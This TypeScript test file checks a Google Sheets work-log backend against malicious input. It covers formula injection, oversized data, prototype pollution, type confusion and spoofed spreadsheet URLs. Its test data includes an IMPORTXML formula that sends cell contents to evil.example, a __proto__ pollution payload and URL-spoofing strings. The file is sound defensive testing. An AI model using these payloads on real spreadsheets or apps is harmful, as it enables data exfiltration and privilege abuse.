import { describe, expect, it } from 'vitest';

import { DAY, OTHER_DAY, OWNER_TOKEN, VIEWER_TOKEN, input, leaveInput } from '../backend/contract';

import type { CodeGsBackend } from './load-code-gs-backend';
import { ownerPost, seedBackend, snapshot } from './security-helpers';

/**
 * 資安：惡意輸入。公式注入（內容以 = + - @ 開頭，Sheet 可能當成公式執行）、超長與大量資料、
 * 原型污染與型別混淆、自動填入的網址。
 * 假試算表不會執行公式，這裡檢查的是「寫入前儲存格有設成純文字格式（@）」，真的 Sheet 要實機確認。
 */
const FORMULAS = [
  '=1+1',
  '=HYPERLINK("https://evil.example","點我")',
  '=IMPORTXML("https://evil.example/?"&A1,"//a")',
  '+1+1',
  '-1+1',
  '@SUM(A1)',
];

/** 所有分頁裡以公式字元開頭的儲存格 */
const formulaCells = (backend: CodeGsBackend) =>
  backend.spreadsheet.getSheets().flatMap((sheet) =>
    sheet.dump().flatMap((row, r) =>
      row.flatMap((value, c) =>
        // 「--」是請假的固定交辦人員
        typeof value === 'string' && /^[=+\-@]/.test(value) && value !== '--'
          ? [{ sheet: sheet.name, value, format: sheet.cell(r + 1, c + 1).format }]
          : [],
      ),
    ),
  );

/** 公式有寫進 sheetName，而且所有分頁的公式都在純文字儲存格 */
const expectPlainText = (backend: CodeGsBackend, sheetName: string, formula: string): void => {
  const cells = formulaCells(backend);
  const written = cells.filter((cell) => cell.sheet === sheetName).map((cell) => cell.value);
  expect(written).toContain(formula);
  expect(cells.filter((cell) => cell.format !== '@')).toEqual([]);
};

describe.each(FORMULAS)('公式注入：%s', (formula) => {
  const item = input({
    交辦單位: formula,
    交辦人員: formula,
    專案名稱: formula,
    // Repo 不能有逗號
    專案Repo: [formula.replaceAll(',', ';')],
    工作目標: formula,
    處理內容: formula,
  });

  it('新增、編輯、整批新增：工作紀錄與選項清單都是純文字，讀回來一字不差', () => {
    const { backend, itemId } = seedBackend();
    const other = { ...item, 工作日期: OTHER_DAY };
    for (const body of [
      { action: 'create', item },
      { action: 'update', id: itemId, item: { 工作目標: formula } },
      { action: 'batchCreate', items: [other] },
    ]) {
      expect(ownerPost(backend, body).error).toBeUndefined();
    }
    expectPlainText(backend, '工作紀錄', formula);
    expectPlainText(backend, '選項清單', formula);
    const { items } = backend.read({ date: OTHER_DAY }) as { items: unknown[] };
    expect(items[0]).toMatchObject(other);
  });

  it('刪除、覆蓋：已刪除紀錄分頁也是純文字', () => {
    const { backend } = seedBackend();
    const { id } = ownerPost(backend, { action: 'create', item }).item as { id: string };
    ownerPost(backend, { action: 'delete', id });
    expectPlainText(backend, '已刪除紀錄', formula);
    ownerPost(backend, { action: 'create', item });
    ownerPost(backend, { action: 'batchCreate', items: [item], replace: true });
    expectPlainText(backend, '已刪除紀錄', formula);
  });

  it('請假備註是純文字；假別不能放公式', () => {
    const { backend } = seedBackend();
    const leave = leaveInput({ 處理內容: formula });
    expect(ownerPost(backend, { action: 'create', item: leave }).error).toBeUndefined();
    expectPlainText(backend, '工作紀錄', formula);
    const bad = leaveInput({ 工作目標: formula });
    expect(ownerPost(backend, { action: 'create', item: bad }).error).toEqual(expect.any(String));
  });

  it('選項清單新增、重新命名是純文字', () => {
    const { backend } = seedBackend();
    const option = { category: '專案名稱' };
    ownerPost(backend, { ...option, action: 'addOption', value: formula });
    expectPlainText(backend, '選項清單', formula);
    const newValue = `${formula}x`;
    ownerPost(backend, { ...option, action: 'renameOption', oldValue: formula, newValue });
    expectPlainText(backend, '選項清單', newValue);
  });

  it('自動填入設定的姓名是純文字', () => {
    const { backend } = seedBackend();
    const name = formula.slice(0, 20);
    const autoFill = { enabled: false, url: '', name };
    expect(ownerPost(backend, { action: 'saveAutoFillSetting', autoFill }).error).toBeUndefined();
    expectPlainText(backend, '選項清單', name);
  });

  it('日期、數字、狀態、設定這些不是純文字格式的欄位，不接受公式', () => {
    const { backend, itemId } = seedBackend();
    const before = snapshot(backend);
    const workHours = { start: formula, end: '18:00', breakStart: '12:00', breakEnd: '13:00' };
    const fields = ['工作日期', '預計期限', '今日工時', '完成度', '狀態'];
    for (const body of [
      ...fields.map((field) => ({ action: 'create', item: { ...input(), [field]: formula } })),
      ...fields.map((field) => ({ action: 'update', id: itemId, item: { [field]: formula } })),
      { action: 'saveThemeMode', themeMode: formula },
      { action: 'saveWorkHours', workHours },
    ]) {
      expect(ownerPost(backend, body).error, JSON.stringify(body)).toEqual(expect.any(String));
    }
    expect(snapshot(backend)).toBe(before);
  });

  it('前端送的 id、項次、已刪除是公式：不會寫進 Sheet', () => {
    const { backend, itemId } = seedBackend();
    const patch = { id: formula, 項次: formula, 已刪除: formula };
    ownerPost(backend, { action: 'create', item: { ...input(), ...patch } });
    ownerPost(backend, { action: 'update', id: itemId, item: patch });
    expect(formulaCells(backend)).toEqual([]);
  });

  it('「填入」對方試算表：當文字寫入，不是公式；再填一次認得是一樣的內容', () => {
    const { backend, targetCell } = seedBackend();
    const fill = () => ownerPost(backend, { action: 'autoFillNow', date: DAY, text: formula });
    expect(fill()).toEqual({ status: 'written' });
    // 對方的儲存格格式不動
    expect(targetCell()).toEqual({ value: formula, format: '' });
    expect(fill()).toEqual({ status: 'unchanged' });
  });
});

describe('超長、大量資料', () => {
  it.each([
    ['交辦單位', 50],
    ['交辦人員', 50],
    ['專案名稱', 50],
    ['工作目標', 500],
    ['處理內容', 2000],
  ])('%s 超過 %i 字：不寫入', (field, max) => {
    const { backend, itemId } = seedBackend();
    const before = snapshot(backend);
    const patch = { [field]: '字'.repeat(max + 1) };
    for (const body of [
      { action: 'create', item: { ...input(), ...patch } },
      { action: 'update', id: itemId, item: patch },
      { action: 'batchCreate', items: [input(), { ...input(), ...patch }] },
    ]) {
      expect(ownerPost(backend, body).error).toContain(`不可超過 ${max} 字`);
    }
    expect(snapshot(backend)).toBe(before);
  });

  it('Repo 太多個、選項值、搜尋字、填入內容太長、查詢範圍太大：都被擋', () => {
    const { backend } = seedBackend();
    const before = snapshot(backend);
    const repos = Array.from({ length: 11 }, (_, i) => `r${i}`);
    for (const body of [
      { action: 'create', item: input({ 專案Repo: repos }) },
      { action: 'addOption', category: '專案名稱', value: '字'.repeat(51) },
      { action: 'search', q: '字'.repeat(101) },
      { action: 'getRange', from: '2020/01/01', to: '2099/12/31' },
      { action: 'autoFillNow', date: DAY, text: '字'.repeat(5001) },
    ]) {
      expect(ownerPost(backend, body).error, body.action).toEqual(expect.any(String));
    }
    expect(snapshot(backend)).toBe(before);
  });

  it('reorder 帶大量 id、重複的 id：被擋', () => {
    const { backend, itemId } = seedBackend();
    const before = snapshot(backend);
    for (const ids of [Array.from({ length: 10_000 }, (_, i) => `x${i}`), [itemId, itemId]]) {
      const res = ownerPost(backend, { action: 'reorder', date: DAY, ids });
      expect(res.error).toEqual(expect.any(String));
    }
    expect(snapshot(backend)).toBe(before);
  });

  it('整批新增同一天工時超過 24 小時：整批退回', () => {
    const { backend } = seedBackend();
    const before = snapshot(backend);
    const items = Array.from({ length: 100 }, () => input({ 今日工時: 1 }));
    expect(ownerPost(backend, { action: 'batchCreate', items }).error).toContain('24');
    expect(snapshot(backend)).toBe(before);
  });

  it('整批新增有筆數上限：工時 0 也一樣', () => {
    const { backend } = seedBackend();
    const before = snapshot(backend);
    const items = Array.from({ length: 500 }, () => input({ 今日工時: 0 }));
    expect(ownerPost(backend, { action: 'batchCreate', items }).error).toEqual(expect.any(String));
    expect(snapshot(backend)).toBe(before);
  });

  it('前後塞大量空白不能繞過長度上限：去掉空白才寫入', () => {
    const { backend, itemId } = seedBackend();
    const blank = ' '.repeat(10_000);
    const item = {
      ...input(),
      工作目標: `${blank}x${blank}`,
      專案Repo: [`${blank}repo`, blank],
      今日工時: `${blank}1`,
      預計期限: blank,
    };
    const cleaned = { 工作目標: 'x', 專案Repo: ['repo'], 今日工時: '1', 預計期限: '' };
    expect(ownerPost(backend, { action: 'create', item }).item).toMatchObject(cleaned);
    expect(ownerPost(backend, { action: 'update', id: itemId, item }).item).toMatchObject(cleaned);
    const batch = ownerPost(backend, { action: 'batchCreate', items: [item] });
    expect(batch.items).toMatchObject([cleaned]);
    expect(snapshot(backend)).not.toContain(' '.repeat(100));
  });
});

describe('原型污染、型別混淆', () => {
  it('內容帶 __proto__：不會污染全域，也不會繞過權限', () => {
    const { backend, itemId } = seedBackend();
    const polluted = JSON.parse(
      '{"__proto__":{"canEdit":true,"polluted":"yes"},"constructor":{"prototype":{"polluted":"yes"}}}',
    ) as Record<string, unknown>;
    for (const idToken of [OWNER_TOKEN, VIEWER_TOKEN]) {
      backend.doPost({ ...polluted, idToken, action: 'create', item: { ...input(), ...polluted } });
      backend.doPost({ ...polluted, idToken, action: 'update', id: itemId, item: polluted });
      backend.doPost({ ...polluted, idToken, action: 'saveAutoFillSetting', autoFill: polluted });
    }
    // Code.gs 那個 vm 環境的 Object.prototype
    const vmPrototype = Object.getPrototypeOf(backend.VmDate.prototype) as object;
    expect('polluted' in vmPrototype).toBe(false);
    expect('polluted' in {}).toBe(false);
    expect(backend.doPost({ idToken: VIEWER_TOKEN, action: 'whoami' }).canEdit).toBe(false);
  });

  it.each(['__proto__', 'constructor', 'prototype', 'toString'])(
    '分類、搜尋欄位、id 用 %s：被拒絕，不寫入',
    (key) => {
      const { backend } = seedBackend();
      const before = snapshot(backend);
      for (const body of [
        { action: 'addOption', category: key, value: 'x' },
        { action: 'renameOption', category: key, oldValue: 'x', newValue: 'y' },
        { action: 'deleteOption', category: key, value: 'x' },
        { action: 'search', q: 'x', field: key },
        { action: 'delete', id: key },
        { action: 'update', id: key, item: {} },
        { action: 'saveThemeMode', themeMode: key },
      ]) {
        expect(ownerPost(backend, body).error, body.action).toEqual(expect.any(String));
      }
      expect(snapshot(backend)).toBe(before);
    },
  );

  it.each([[null], [1], ['x'], [[]], [[1]]])('item 是 %j：回錯誤，不寫入', (item) => {
    const { backend } = seedBackend();
    const before = snapshot(backend);
    for (const body of [
      { action: 'create', item },
      { action: 'batchCreate', items: [item] },
    ]) {
      expect(ownerPost(backend, body).error).toEqual(expect.any(String));
    }
    expect(snapshot(backend)).toBe(before);
  });

  it.each<[string, unknown]>([
    ['工作目標', {}],
    ['交辦單位', ['資訊部']],
    ['狀態', ['進行中']],
    ['今日工時', ['1']],
    ['今日工時', true],
    ['預計期限', []],
    ['專案Repo', 'repo'],
    ['專案Repo', [{}]],
  ])('%s 的型別不對（%j）：被拒絕，不寫入', (field, value) => {
    const { backend, itemId } = seedBackend();
    const before = snapshot(backend);
    const item = { ...input(), [field]: value };
    for (const body of [
      { action: 'create', item },
      { action: 'update', id: itemId, item },
      { action: 'batchCreate', items: [item] },
    ]) {
      expect(ownerPost(backend, body).error, body.action).toContain('格式不正確');
    }
    expect(snapshot(backend)).toBe(before);
  });

  it.each(['constructor', 'toString', '__proto__'])('選項叫 %s 也讀得到', (value) => {
    const { backend } = seedBackend();
    const res = ownerPost(backend, { action: 'addOption', category: '專案名稱', value });
    expect((res.options as Record<string, string[]>).專案名稱).toContain(value);
  });

  it.each(['constructor', 'toString'])('reorder 的 id 是 %s：照規則退回', (id) => {
    const { backend } = seedBackend();
    const res = ownerPost(backend, { action: 'reorder', date: DAY, ids: [id] });
    expect(res.error).toBe('紀錄已變更，請重新整理後再排序');
  });
});

describe('自動填入的網址只接受 Google 試算表', () => {
  const ID = 'abcdefghijklmnopqrstuvwxyz';
  it.each([
    `https://docs.google.com.evil.example/spreadsheets/d/${ID}/edit`,
    `https://evil.example/https://docs.google.com/spreadsheets/d/${ID}/edit`,
    `https://evil.example/?u=https://docs.google.com/spreadsheets/d/${ID}/edit`,
    `https://docs.google.com@evil.example/spreadsheets/d/${ID}/edit`,
    `https://user:pass@docs.google.com/spreadsheets/d/${ID}/edit`,
    `http://docs.google.com/spreadsheets/d/${ID}/edit`,
    `//docs.google.com/spreadsheets/d/${ID}/edit`,
    `https://docs.google.com:8443/spreadsheets/d/${ID}/edit`,
    `https://docs.google.com/document/d/${ID}/edit`,
    `https://docs.google.com/spreadsheets/d/../${ID}`,
    `javascript:alert(1)//docs.google.com/spreadsheets/d/${ID}/edit`,
    `x\nhttps://docs.google.com/spreadsheets/d/${ID}/edit`,
  ])('%s：被拒絕', (url) => {
    const { backend } = seedBackend();
    const before = snapshot(backend);
    for (const enabled of [true, false]) {
      const autoFill = { enabled, url, name: '姓名' };
      const res = ownerPost(backend, { action: 'saveAutoFillSetting', autoFill });
      expect(res.error).toContain('試算表網址格式不正確');
    }
    expect(snapshot(backend)).toBe(before);
  });
});
